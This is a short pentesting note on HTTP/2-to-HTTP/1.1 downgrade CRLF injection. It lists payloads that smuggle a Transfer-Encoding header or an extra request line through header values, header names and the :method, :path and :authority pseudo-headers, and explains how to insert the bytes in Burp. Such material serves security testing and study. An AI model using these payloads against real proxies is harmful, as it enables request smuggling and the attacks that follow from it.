# Further H2 Vulnerabilities - CRLF in the downgrade

A proxy that validates `content-length` can still break if it copies attacker CR/LF out of HTTP/2 fields into the HTTP/1.1 text. RFC 9113 forbids CR/LF/NUL in field values and controls/uppercase in names, but not every proxy enforces it. Inject `\r\n` to add a `Transfer-Encoding` header (or a whole request line) on rewrite.

Header **value** injection - value `asd\r\nTransfer-Encoding: chunked` rewrites to two headers:

```
dummy      asd\r\nTransfer-Encoding: chunked
```

Header **name** injection - `dummy: asd\r\nTransfer-Encoding` (value `chunked`) same effect.

Request-line injection via **`:method`**:

```
:method    POST / HTTP/1.1\r\nTransfer-Encoding: chunked\r\nDummy: asd
```

Test CRLF one at a time in each injection point:

```
header value   dummy: asd\r\nTE: chunked
header name    dummy: x\r\nTE   (value chunked)
:method        POST / HTTP/1.1\r\nTE: chunked\r\nX: y
:path          /\r\nTE: chunked\r\nX: y
:authority     host\r\nTE: chunked
```

Burp: **Hex** view to insert `0d`/`0a` at the injection point; **Inspector -> Request Attributes** to edit pseudo-header values directly.
